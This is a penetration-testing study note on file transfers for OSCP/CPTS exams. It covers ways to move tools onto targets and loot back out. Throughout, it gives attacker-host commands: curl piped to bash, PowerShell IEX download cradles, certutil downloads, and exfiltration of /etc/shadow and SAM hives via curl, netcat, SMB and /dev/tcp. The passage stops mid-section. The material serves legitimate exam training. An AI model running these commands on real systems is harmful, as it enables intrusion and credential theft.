# File Transfers

On almost every box you'll need to move files: **enumeration scripts and exploits onto the target**, and **loot back to your machine** (hashes, configs, DB dumps, registry hives). Meterpreter has a built-in `upload`/`download`, but with a plain reverse shell you have to do it yourself. On OSCP, a plain shell is what you'll usually have.

There are many methods because targets differ: one has `wget`, another only `curl`, another has a firewall blocking your HTTP server entirely. Learn several.

Related: [[post_exploitation]] · [[peas]] · [[ssh]] · [[shells]] · HTB Academy's _File Transfers_ module goes much deeper. · [[impacket]] · [[0.8 lateral_movement]]

> **Placeholders:** `ATTACKER_IP` = your VPN IP (`ip a show tun0`). Port `8000` below. Use 80/443 if the target's outbound traffic is filtered.

> **No internet in the exam.** Exam targets usually can't reach GitHub. Download every script you might need (PowerView, PSUpload, winPEAS, nc.exe…) into `~/tools` **before the exam**, and serve them from your own machine. HTB's examples that pull from `raw.githubusercontent.com` won't work there.

## Contents

- [[#Pick a Method|Pick a Method]]
- [[#1. Your Side — Servers to Run on the Attacker Machine|1. Your Side — Servers to Run on the Attacker Machine]]
- [[#2. Windows — Download to the Target|2. Windows — Download to the Target]]
- [[#3. Windows — Upload to You (exfiltration)|3. Windows — Upload to You (exfiltration)]]
- [[#4. Linux — Download to the Target|4. Linux — Download to the Target]]
- [[#5. Linux — Upload to You (exfiltration)|5. Linux — Upload to You (exfiltration)]]
- [[#6. scp (with SSH credentials)|6. scp (with SSH credentials)]]
- [[#7. Netcat / Ncat — both directions, any port|7. Netcat / Ncat]]
- [[#8. Transferring Files with Code|8. Transferring Files with Code]]
- [[#9. PowerShell Remoting (WinRM) — Windows to Windows|9. PowerShell Remoting (WinRM)]]
- [[#10. RDP — copy-paste and shared drives|10. RDP]]
- [[#11. Protected Transfers — encrypt sensitive loot|11. Protected Transfers]]
- [[#12. Validating a Transfer|12. Validating a Transfer]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

---

## Pick a Method

|Situation|Method|
|---|---|
|Linux target with `wget` or `curl`|**Python HTTP server** → `wget` / `curl` (§4)|
|Linux target, no wget/curl/Python|**bash `/dev/tcp`** (§4) · nc · base64|
|You have SSH credentials|**scp** (§6)|
|Windows target, PowerShell available|**`(New-Object Net.WebClient).DownloadFile`** / `iwr` (§2)|
|Windows target, cmd only|**SMB share** (`copy \\ATTACKER_IP\share\…`) → `certutil` → `curl.exe` (Win10+) (§2)|
|Windows, SMB (445) blocked outbound|**WebDAV** over HTTP (§3) · or HTTP download|
|Run a script without saving it|**In-memory**: `IEX (…).DownloadString(…)` (Windows) · `curl … \| sh` (Linux)|
|Firewall blocks every connection / no download tools|**base64** copy-paste through your shell (§2, §3, §4)|
|Getting files **back** to you|Windows: **SMB share** / **uploadserver** · Linux: **uploadserver** (`curl -F`) / **nc** / **scp** / web server on the target (§5)|
|No wget/curl, but Python/PHP/Perl/Ruby|**Code one-liners** (§8)|
|Windows, PowerShell blocked|**cscript** + JS/VBS (§8) · certutil · SMB|
|Only outbound allowed from the target|**Netcat**: you listen, the target connects (§7 B)|
|Windows → Windows inside the network, only WinRM open|**PowerShell Remoting** `Copy-Item -ToSession` (§9)|
|You have an RDP session|**`/drive:`** shared folder → `\\tsclient\…` (§10)|
|Sensitive loot (NTDS.dit, hives, passwords) over an unencrypted channel|**Encrypt first**: `openssl enc` / Invoke-AESEncryption (§11)|
|Non-interactive shell (web shell, blind command)|One-liners only: `certutil`, PowerShell one-liner, **FTP command file** (§2)|

---

## 1. Your Side — Servers to Run on the Attacker Machine

Start the server in the folder that holds your tools (download) or where loot should land (upload).

|Server|Command|Use for|
|---|---|---|
|**HTTP** (download only)|`python3 -m http.server 8000`|`wget`, `curl`, `iwr`, `DownloadFile`, `certutil`|
|**HTTP + upload**|`python3 -m uploadserver 8000`|Downloads **and** uploads (`/upload` page). Install: `pip3 install uploadserver`|
|**SMB**|`sudo impacket-smbserver share $(pwd) -smb2support -username kali -password kali`|Windows: `copy`, run from share, upload loot. Kali: `impacket-smbserver` = `smbserver.py`|
|**FTP**|`sudo python3 -m pyftpdlib --port 21` (add `--write` to allow uploads)|Windows `ftp.exe` / `WebClient`. Install: `pip3 install pyftpdlib`. Default port 2121, anonymous login|
|**WebDAV**|`sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous`|Windows "SMB" over HTTP when 445 is blocked. Install: `pip3 install wsgidav cheroot`|
|**netcat**|`nc -lvnp 8000 > file`|Catch a raw upload/POST|

> **Reading the HTTP server log:** a `200` line means the target fetched the file. **No line at all** means the target never reached you (wrong IP, firewall, wrong port), so fix the network, not the command.

> On Kali, `pip3 install` may refuse with "externally-managed-environment": use `pipx install uploadserver` or add `--break-system-packages`.

---

## 2. Windows — Download to the Target

> **Where to save:** `C:\Windows\Temp`, `C:\Users\Public`, or your own `%TEMP%` are writable by normal users. `C:\Temp` often doesn't exist.

### PowerShell — WebClient and Invoke-WebRequest

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
# Save to disk — works in every PowerShell version, fast
(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP:8000/nc.exe','C:\Windows\Temp\nc.exe')

# Invoke-WebRequest (PS 3.0+) — slower on big files. Aliases: iwr (also curl / wget in PS 5.1)
iwr http://ATTACKER_IP:8000/winPEASx64.exe -OutFile C:\Windows\Temp\wp.exe

# In memory ("fileless") — download a .ps1 and run it, nothing written to disk
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/PowerView.ps1')
(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/PowerView.ps1') | IEX    # same, pipeline form
```

```powershell
# ── TARGET MACHINE (cmd) — PowerShell one-liner from cmd or a web shell ──
powershell -c "(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP:8000/nc.exe','C:\Windows\Temp\nc.exe')"
```

|WebClient method|Does|
|---|---|
|`DownloadFile(url, path)`|Save to a file|
|`DownloadString(url)`|Return the content as text → pipe into `IEX` to run it in memory|
|`DownloadData(url)`|Return raw bytes (e.g. to load a .NET assembly in memory)|
|`…Async` versions|Same, without blocking the shell. Rarely needed|

> **In-memory only works for PowerShell scripts** (`.ps1`). An `.exe` still has to be saved to disk and run.

> **More download one-liners ("cradles")**, and their differences in proxy support and whether they touch disk: [HarmJ0y's list](https://gist.github.com/HarmJ0y/bb48307ffa663256e239).

### PowerShell errors and fixes

|Error|Fix|
|---|---|
|`…Internet Explorer engine is not available, or Internet Explorer's first-launch configuration is not complete`|Add **`-UseBasicParsing`** to `iwr` (PS 5.1 only. In PS 7 it's the default)|
|`Could not establish trust relationship for the SSL/TLS secure channel` (self-signed HTTPS)|Run first: `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}` (PS 5.1). PS 7: `iwr … -SkipCertificateCheck`|
|`The request was aborted: Could not create SSL/TLS secure channel` (older Windows)|Force TLS 1.2: `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12`|
|Script downloads, but `IEX` throws `This script contains malicious content and has been blocked by your antivirus`|**AMSI/Defender** caught a known script (PowerView, Mimikatz…). Try a different tool or method. Note it for the report|
|Nothing in your server log|Network problem: wrong IP/port, or outbound filtered → try port 80/443, or SMB/base64|

### cmd-only tools

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
certutil -urlcache -split -f http://ATTACKER_IP:8000/nc.exe C:\Windows\Temp\nc.exe
curl.exe http://ATTACKER_IP:8000/nc.exe -o C:\Windows\Temp\nc.exe      # real curl, built into Win10 1803+ / Server 2019+
```

> **certutil** is a signed Microsoft binary (a LOLBAS, see [[windows]]), but Defender now commonly flags `certutil -urlcache` downloads. Prefer PowerShell or SMB when AV is active.

> **Type `curl.exe`, not `curl`, in PowerShell 5.1.** There, `curl` is an alias for `Invoke-WebRequest`, which takes different options.

### SMB share — best for Windows (both directions)

Windows speaks SMB natively, so a share on your box works without any download tool at all. It also lets you copy loot **back** (§3).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo impacket-smbserver share $(pwd) -smb2support                                 # anonymous
sudo impacket-smbserver share $(pwd) -smb2support -username kali -password kali    # with creds (newer Windows)
```

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
copy \\ATTACKER_IP\share\winPEASx64.exe C:\Windows\Temp\     # download
\\ATTACKER_IP\share\winPEASx64.exe                           # or run it straight from the share

# "…your organization's security policies block unauthenticated guest access"
#   → newer Windows refuses anonymous shares. Restart the server WITH creds, then map it:
net use n: \\ATTACKER_IP\share /user:kali kali
copy n:\nc.exe C:\Windows\Temp\
net use n: /delete                                           # disconnect when done
```

> **`copy \\IP\share\file` fails with any error?** Map the share with `net use` first (above). It often fixes it even when creds aren't the problem.

> Outbound **445 is often blocked** in real networks (less so in labs). If the copy hangs, use HTTP, or WebDAV (§3).

### FTP

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo python3 -m pyftpdlib --port 21          # anonymous, read-only, serves the current folder
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
(New-Object Net.WebClient).DownloadFile('ftp://ATTACKER_IP/file.txt','C:\Users\Public\file.txt')
```

**Non-interactive shell** (web shell, blind command execution): `ftp.exe` would wait for typed input and hang. Write the FTP commands into a file and let `ftp` read them:

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
echo open ATTACKER_IP > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo GET file.txt >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
#   -n = don't auto-login (USER line does it) · -s: = read commands from this file · -v = quiet
```

> `binary` matters: without it, `.exe` and `.zip` files get corrupted. Windows `ftp.exe` only supports **active** mode, so the transfer can fail behind NAT. On the exam VPN it usually works.

### base64 — no network connection needed

For small files, when the target can't reach any of your servers: encode on your machine, paste the text into the target's PowerShell, decode.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
md5sum id_rsa                          # note the hash
base64 -w 0 id_rsa; echo               # -w 0 = one line · echo adds a final newline
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("<base64>"))
Get-FileHash C:\Users\Public\id_rsa -Algorithm MD5          # must match your md5sum
```

> **Size limits:** cmd.exe accepts at most **8,191 characters** per command, and web shells often fail on long strings. Use PowerShell, and keep this for small files (keys, scripts, small binaries).

---

## 3. Windows — Upload to You (exfiltration)

Typical loot: SAM/SYSTEM hives, KeePass files, configs, BloodHound zips. Where it comes from → [[0.7 cred_harvesting]] · [[credentials]].

### SMB share (simplest)

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
# 1. Connect your Kali share as drive N:  (share name + user/pass = what you gave impacket-smbserver)
net use n: \\ATTACKER_IP\share /user:kali kali
# 2. copy <from target> <to N:> → the file lands in the folder you shared on Kali
copy C:\Windows\Temp\sam.hive n:\
# 3. Disconnect when done
net use n: /delete
```

> The `#` lines are notes. Paste only the commands into cmd, because `#` isn't a comment there.

### WebDAV — when SMB (445) is blocked

**WebDAV** lets a web server behave like a file share over **HTTP (80/443)**, which firewalls usually allow out. When Windows can't reach `\\IP\share` over SMB, it tries **WebDAV over HTTP** automatically, so the same `copy \\…` commands work.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo pip3 install wsgidav cheroot
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous     # /tmp is shared, read-write
```

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
dir \\ATTACKER_IP\DavWWWRoot                                   # root of the WebDAV server
copy C:\Users\john\Desktop\SourceCode.zip \\ATTACKER_IP\DavWWWRoot\
copy C:\Users\john\Desktop\SourceCode.zip \\ATTACKER_IP\sharefolder\   # or a real folder in /tmp
```

> **`DavWWWRoot`** isn't a real folder. It's a keyword telling Windows "the root of the WebDAV server". Use a real folder name instead if one exists in your `--root`.

> **Needs the WebClient service** on the target. It's present on Windows 10/11 workstations, but usually **not installed on Windows Server**. If `dir \\IP\DavWWWRoot` fails on a server, use HTTP upload instead.

> **Correction to the HTB text:** HTB's WebDAV upload examples use `192.168.49.129`, which is the **target**. They should use the WebDAV server's IP (`.128`, the attacker).

### HTTP upload — uploadserver + PSUpload.ps1

PowerShell has no built-in "upload file" command. HTB's `PSUpload.ps1` adds `Invoke-FileUpload`.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
pip3 install uploadserver
python3 -m uploadserver 8000                    # files land in the current folder
# before the exam: wget https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1 -P ~/tools
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/PSUpload.ps1')
Invoke-FileUpload -Uri http://ATTACKER_IP:8000/upload -File C:\Windows\System32\drivers\etc\hosts
#   [+] File Uploaded:  C:\Windows\System32\drivers\etc\hosts
#   [+] FileHash:  5E7241D66FD77E9E8EA866B6278B2373          ← compare with md5sum on your side
```

Without the script, PowerShell 7 and `curl.exe` can upload to uploadserver directly:

```powershell
curl.exe -F "files=@C:\Windows\Temp\sam.hive" http://ATTACKER_IP:8000/upload     # Win10 1803+
```

### base64 POST → netcat

Send the file as base64 text in an HTTP POST, and catch it with netcat:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 8000
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Windows\System32\drivers\etc\hosts'))
Invoke-WebRequest -Uri http://ATTACKER_IP:8000/ -Method POST -Body $b64
```

The netcat window shows HTTP headers (`POST / HTTP/1.1`, `User-Agent: …`), then a blank line, then the base64. **Copy only the base64 after the blank line**:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
echo '<base64>' | base64 -d > hosts
md5sum hosts
```

> PowerShell keeps waiting for an HTTP reply that netcat never sends. Press **Ctrl+C** in netcat once the data has arrived.

### base64 copy-paste (no connection at all)

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Windows\system32\drivers\etc\hosts"))
Get-FileHash "C:\Windows\system32\drivers\etc\hosts" -Algorithm MD5 | select Hash
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
echo '<base64>' | base64 -d > hosts
md5sum hosts                           # must match (case doesn't matter)
```

> **Correction to the HTB text:** HTB encodes with `Get-Content -Encoding byte`. That works in Windows PowerShell 5.1, but **fails in PowerShell 7** (there it's `-AsByteStream`). `[IO.File]::ReadAllBytes()` works in both. HTB's `base64 -d -w 0` also contains a pointless `-w 0`, which only affects encoding.

### FTP upload

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo python3 -m pyftpdlib --port 21 --write        # --write = allow uploads (anonymous)
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
(New-Object Net.WebClient).UploadFile('ftp://ATTACKER_IP/ftp-hosts', 'C:\Windows\System32\drivers\etc\hosts')

# ── TARGET MACHINE (cmd, non-interactive) ─────────────────────
echo open ATTACKER_IP > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo PUT c:\windows\system32\drivers\etc\hosts >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

### evil-winrm session

```powershell
# ── inside evil-winrm ─────────────────────────────────────────
upload /home/kali/tools/winPEASx64.exe      # to the target's current folder
download C:\Windows\Temp\sam.hive           # back to your current folder
```

---

## 4. Linux — Download to the Target

Most Linux malware, and most of your transfers, use **HTTP**. Real attackers' scripts typically try `curl`, then `wget`, then Python. Do the same: check what's there first.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
which curl wget python3 python php perl nc bash busybox 2>/dev/null    # what can I use?
cd /tmp                                      # or /dev/shm if /tmp is noexec
```

> **`/tmp` mounted `noexec`?** `mount | grep /tmp`. If it shows `noexec`, files there won't run. Use `/dev/shm`, your home dir, or pipe scripts to `sh`.

### wget / curl

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/linpeas.sh        # -O (capital) = output file
curl http://ATTACKER_IP:8000/linpeas.sh -o /tmp/linpeas.sh        # -o (lowercase) = output file
chmod +x /tmp/linpeas.sh
```

> **Capital vs lowercase:** wget uses `-O`, curl uses `-o`. Mixing them up is the most common mistake. (`wget -o` writes wget's **log** to that file, not the download.)

### Fileless — run it without saving it

The download goes through a pipe `|` straight into the interpreter, so no file lands in `/tmp`.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
curl -s http://ATTACKER_IP:8000/linpeas.sh | bash           # shell script → bash
wget -qO- http://ATTACKER_IP:8000/script.py | python3       # Python script → python3
#   wget -qO-  =  quiet, write the download to stdout (the "-" means stdout)
```

> "Fileless" is about **your** file. Some payloads still create temporary files themselves (e.g. a `mkfifo` reverse shell creates a named pipe on disk).

### bash `/dev/tcp` — no wget, curl or Python

Bash (2.04+, **not** `sh`/`dash`) can open a TCP connection through the special path `/dev/tcp/<ip>/<port>`. You write the HTTP request by hand:

```bash
# ── TARGET MACHINE (bash) ─────────────────────────────────────
exec 3<>/dev/tcp/ATTACKER_IP/8000                          # 1. open connection as file descriptor 3
echo -e "GET /linpeas.sh HTTP/1.0\r\n\r\n" >&3             # 2. send the request
cat <&3 > linpeas.raw                                      # 3. save the reply (HTTP headers + file)
sed '1,/^\r$/d' linpeas.raw > linpeas.sh                   # 4. strip the headers (everything up to the first blank line)
```

> **Use `HTTP/1.0`, not HTTP's `HTTP/1.1`.** With 1.1 the server keeps the connection open after sending the file, so `cat` hangs until it times out. 1.0 closes it straight away.

> **Not working?** `bash -c 'echo > /dev/tcp/ATTACKER_IP/8000' && echo open` tests the feature. If you're in `sh`, run `bash` first.

### netcat (no HTTP needed)

All variants (traditional / OpenBSD / Ncat, either side listening) → §7.

```bash
# ── TARGET MACHINE — receiver ──
nc -lvnp 9001 > linpeas.sh
# ── ATTACKER MACHINE — sender ──
nc -q 0 TARGET_IP 9001 < linpeas.sh        # -q 0: close when the file is sent
```

### base64 (no connection at all)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
md5sum id_rsa                           # note the hash
base64 -w 0 id_rsa; echo                # -w 0 = one long line · echo = newline after it, easier to copy
# ── TARGET MACHINE ────────────────────────────────────────────
echo -n '<base64>' | base64 -d > id_rsa
md5sum id_rsa                           # must match
```

> Very large base64 pastes can get truncated by the terminal. **Always validate** (§12).

### scp — pull from your own SSH server

If the target can reach **port 22 on your machine**, it can pull files from you with `scp` (**run on the target**). See §6 for starting SSH on Kali.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
scp xfer@ATTACKER_IP:/home/xfer/linpeas.sh /tmp/          # user@host:remote-path  local-path
```

---

## 5. Linux — Upload to You (exfiltration)

|From the target|Method|
|---|---|
|curl available|**uploadserver** (HTTP or HTTPS) ↓|
|Python / PHP / Ruby on the target|**Start a web server on the target** and download from it ↓|
|nc available|`nc -lvnp 9001 > loot.tgz` (you) · `nc -q 0 ATTACKER_IP 9001 < loot.tgz` (target)|
|SSH|`scp` (§6)|
|Tiny file|`base64 -w0 file` on target → copy the text → `echo '<b64>' \| base64 -d > file` on your box|

> Bundle many files first: `tar czf /tmp/loot.tgz /path/to/stuff`. One transfer, and one hash to check.

### uploadserver — HTTP or HTTPS

```bash
# ── ATTACKER MACHINE — plain HTTP ─────────────────────────────
pip3 install uploadserver               # Kali: pipx install uploadserver, or add --break-system-packages
python3 -m uploadserver 8000
```

**HTTPS version** (encrypted: the loot isn't readable on the wire, and blends in with normal web traffic on 443):

```bash
# ── ATTACKER MACHINE — HTTPS ──────────────────────────────────
# 1. Self-signed certificate + key in ONE file (server.pem) in your home dir
openssl req -x509 -out ~/server.pem -keyout ~/server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
# 2. Serve from a SEPARATE, empty folder — server.pem contains your private key, don't serve it
mkdir ~/https && cd ~/https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem     # sudo: ports < 1024 need root
#   File upload available at /upload
#   Serving HTTPS on 0.0.0.0 port 443 ...
```

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
curl -k -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' https://ATTACKER_IP/upload    # several files at once
curl -F 'files=@/tmp/loot.tgz' http://ATTACKER_IP:8000/upload                          # plain HTTP version
#   -F = send as a form upload (implies POST, so HTB's -X POST isn't needed)
#   -k / --insecure = accept your self-signed certificate
```

### Web server on the target — you download from it

If the target has Python, PHP or Ruby, start a tiny web server **on the target** in the folder with the loot, and fetch from your machine. (Already a web server? Copy the file into its web root, e.g. `/var/www/html`, and browse to it.)

```bash
# ── TARGET MACHINE — in the folder holding the loot (use whichever exists) ──
python3 -m http.server 8000
python2.7 -m SimpleHTTPServer 8000
php -S 0.0.0.0:8000
ruby -run -ehttpd . -p8000
busybox httpd -f -p 8000            # busybox builds that include httpd

# ── ATTACKER MACHINE ──────────────────────────────────────────
wget http://TARGET_IP:8000/loot.tgz
```

> **This needs an inbound connection to the target**, which a firewall may block even when outbound works. Pick a high port (≥ 1024: no root needed). Stop the server (Ctrl+C) as soon as you have the file, since it exposes that folder to everyone, and note it for the report.

---

## 6. scp (with SSH credentials)

`scp` copies files over SSH, with the same idea as `cp`: **`scp <from> <to>`**. A remote path is written `user@host:/path`, and the side without `user@host:` is the machine you're typing on.

|You run it on|Command|Direction|
|---|---|---|
|**Your machine** (you have target creds)|`scp linpeas.sh user@TARGET_IP:/tmp/`|you → target|
|**Your machine** (you have target creds)|`scp user@TARGET_IP:/etc/passwd ./`|target → you|
|**The target** (your SSH server running)|`scp xfer@ATTACKER_IP:/home/xfer/linpeas.sh /tmp/`|you → target|
|**The target** (your SSH server running)|`scp /tmp/loot.tgz xfer@ATTACKER_IP:/home/xfer/`|target → you|

```bash
scp -P 2222 file user@TARGET_IP:/tmp/      # non-standard port: capital -P (ssh uses lowercase -p)
scp -i id_rsa file user@TARGET_IP:/tmp/    # with a key
scp -r user@TARGET_IP:/var/www/ ./www/     # whole folder
```

**Running SSH on your own machine** (for the last two rows):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo useradd -m -s /bin/bash xfer && sudo passwd xfer     # throwaway user — never type your real creds on a target
sudo systemctl start ssh
ss -lntp | grep ':22'                                      # LISTEN on 0.0.0.0:22 = ready

# when finished:
sudo systemctl stop ssh && sudo userdel -r xfer
```

> **Correction to the HTB text:** HTB's "SCP Upload" example (`scp /etc/passwd htb-student@10.129.86.90:/home/htb-student/`) runs on the **Pwnbox** and copies a file **to** the target. That's a download to the target, not an upload of loot. Uploading loot means running `scp` on the target with your machine as the destination (row 4).

More SSH options (keys, ports, tunnels) → [[ssh]]. Windows 10+ also has `scp.exe` if the OpenSSH client is installed.

---

## 7. Netcat / Ncat — both directions, any port

Netcat sends whatever goes into it over a raw TCP connection. No HTTP, no server software, and **either side can start the connection**. That matters when a firewall only allows one direction.

> **Which netcat do you have?** There are three common versions, and the "close when finished" option differs:
> 
> |Version|How to spot it|Listen|Close when done|
> |---|---|---|---|
> |**traditional** (Kali's default `nc`)|`nc -h` mentions `-e`|`nc -l -p 8000`|`-q 0`|
> |**OpenBSD** (Ubuntu/Debian default)|`nc -h` mentions `-N`|`nc -l 8000` (no `-p`)|`-N`|
> |**Ncat** (Nmap's; Pwnbox's `nc`)|`ncat --version`|`ncat -l -p 8000`|`--send-only` (sender) / `--recv-only` (receiver)|
> 
> `-q 0` "not recognized" → try `-N`, or use `ncat`. Without one of these the transfer finishes but the connection stays open, so press Ctrl+C after checking the file size.

### A. Target listens, you connect and send (target inbound allowed)

```bash
# ── TARGET MACHINE — receiver (start FIRST) ───────────────────
nc -l -p 8000 > SharpKatz.exe                  # traditional
ncat -l -p 8000 --recv-only > SharpKatz.exe    # Ncat

# ── ATTACKER MACHINE — sender ─────────────────────────────────
nc -q 0 TARGET_IP 8000 < SharpKatz.exe
ncat --send-only TARGET_IP 8000 < SharpKatz.exe
```

### B. You listen, target connects and receives (only outbound allowed — the usual case)

```bash
# ── ATTACKER MACHINE — sender (start FIRST) ───────────────────
sudo nc -l -p 443 -q 0 < SharpKatz.exe         # 443: usually allowed outbound · sudo: port < 1024
sudo ncat -l -p 443 --send-only < SharpKatz.exe

# ── TARGET MACHINE — receiver ─────────────────────────────────
nc ATTACKER_IP 443 > SharpKatz.exe
ncat ATTACKER_IP 443 --recv-only > SharpKatz.exe
cat < /dev/tcp/ATTACKER_IP/443 > SharpKatz.exe   # no nc at all → bash /dev/tcp
```

### C. Loot back to you

```bash
# ── ATTACKER MACHINE — receiver (start FIRST) ─────────────────
nc -lvnp 443 > loot.tgz

# ── TARGET MACHINE — sender ───────────────────────────────────
nc -q 0 ATTACKER_IP 443 < /tmp/loot.tgz
cat /tmp/loot.tgz > /dev/tcp/ATTACKER_IP/443     # no nc → bash /dev/tcp
```

> **The receiver always starts first.** Rule of thumb: the side with `>` (writing to a file) receives, the side with `<` (reading a file) sends. Check with `md5sum` on both sides (§12).

---

## 8. Transferring Files with Code

No `wget`/`curl`/`nc`? Look for a programming language. Python, PHP, Perl and Ruby are common on Linux (Perl is on almost every Linux box). On Windows, **cscript** runs JavaScript and VBScript out of the box.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
which python3 python2 python php perl ruby 2>/dev/null
```

### Download one-liners

|Language|Run with|Download `URL` → `file`|
|---|---|---|
|**Python 3**|`python3 -c`|`python3 -c 'import urllib.request;urllib.request.urlretrieve("http://ATTACKER_IP:8000/LinEnum.sh","LinEnum.sh")'`|
|**Python 2**|`python2.7 -c`|`python2.7 -c 'import urllib;urllib.urlretrieve("http://ATTACKER_IP:8000/LinEnum.sh","LinEnum.sh")'`|
|**PHP**|`php -r`|`php -r '$f=file_get_contents("http://ATTACKER_IP:8000/LinEnum.sh"); file_put_contents("LinEnum.sh",$f);'`|
|**Ruby**|`ruby -e`|`ruby -e 'require "net/http"; File.write("LinEnum.sh", Net::HTTP.get(URI.parse("http://ATTACKER_IP:8000/LinEnum.sh")))'`|
|**Perl**|`perl -e`|`perl -e 'use LWP::Simple; getstore("http://ATTACKER_IP:8000/LinEnum.sh","LinEnum.sh");'`|

**Fileless (pipe into bash):**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
python3 -c 'import urllib.request;print(urllib.request.urlopen("http://ATTACKER_IP:8000/LinEnum.sh").read().decode())' | bash
php -r '$lines = @file("http://ATTACKER_IP:8000/LinEnum.sh"); foreach ($lines as $line) { echo $line; }' | bash
```

**PHP for large or binary files.** `fopen` copies in chunks instead of loading the whole file into memory:

```bash
php -r '$r=fopen("http://ATTACKER_IP:8000/file.bin","rb"); $l=fopen("file.bin","wb"); while($b=fread($r,1024)){fwrite($l,$b);} fclose($l); fclose($r);'
```

> **PHP can't open URLs?** That needs `allow_url_fopen` on. Check with `php -r 'echo ini_get("allow_url_fopen");'`: `1` = on. **Perl:** `LWP::Simple` isn't installed everywhere. `Can't locate LWP/Simple.pm` → use **HTTP::Tiny**, which is built into Perl 5.14+: `perl -MHTTP::Tiny -e 'HTTP::Tiny->new->mirror("http://ATTACKER_IP:8000/LinEnum.sh","LinEnum.sh")'`

### Windows — JavaScript / VBScript with cscript

`cscript.exe` runs script files built into Windows. Create the script on the target, then call it with **URL** and **output file** as arguments.

**wget.js:**

```javascript
var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
WinHttpReq.Open("GET", WScript.Arguments(0), /*async=*/false);
WinHttpReq.Send();
BinStream = new ActiveXObject("ADODB.Stream");
BinStream.Type = 1;
BinStream.Open();
BinStream.Write(WinHttpReq.ResponseBody);
BinStream.SaveToFile(WScript.Arguments(1));
```

**wget.vbs:**

```vbscript
dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP")
dim bStrm: Set bStrm = createobject("Adodb.Stream")
xHttp.Open "GET", WScript.Arguments.Item(0), False
xHttp.Send

with bStrm
    .type = 1
    .open
    .write xHttp.responseBody
    .savetofile WScript.Arguments.Item(1), 2
end with
```

**Getting the script onto the target**, from a shell with no transfer tool, one `echo` per line (cmd):

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
echo var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1"); > C:\Windows\Temp\wget.js
echo WinHttpReq.Open("GET", WScript.Arguments(0), false); >> C:\Windows\Temp\wget.js
echo WinHttpReq.Send(); >> C:\Windows\Temp\wget.js
echo BinStream = new ActiveXObject("ADODB.Stream"); >> C:\Windows\Temp\wget.js
echo BinStream.Type = 1; >> C:\Windows\Temp\wget.js
echo BinStream.Open(); >> C:\Windows\Temp\wget.js
echo BinStream.Write(WinHttpReq.ResponseBody); >> C:\Windows\Temp\wget.js
echo BinStream.SaveToFile(WScript.Arguments(1)); >> C:\Windows\Temp\wget.js
```

**Then run it:**

```powershell
# ── TARGET MACHINE (cmd or PowerShell) ────────────────────────
cscript.exe /nologo C:\Windows\Temp\wget.js http://ATTACKER_IP:8000/PowerView.ps1 C:\Windows\Temp\PowerView.ps1
cscript.exe /nologo C:\Windows\Temp\wget.vbs http://ATTACKER_IP:8000/PowerView.ps1 C:\Windows\Temp\PowerView2.ps1
#   /nologo = hide the Windows Script Host banner
```

> **When is this worth it?** When PowerShell is blocked or heavily monitored and `certutil` gets caught. Otherwise PowerShell (§2) is quicker. Microsoft has deprecated VBScript, so it may be missing on the newest Windows builds. JScript still runs.

### Upload with Python (to uploadserver)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
python3 -m uploadserver 8000

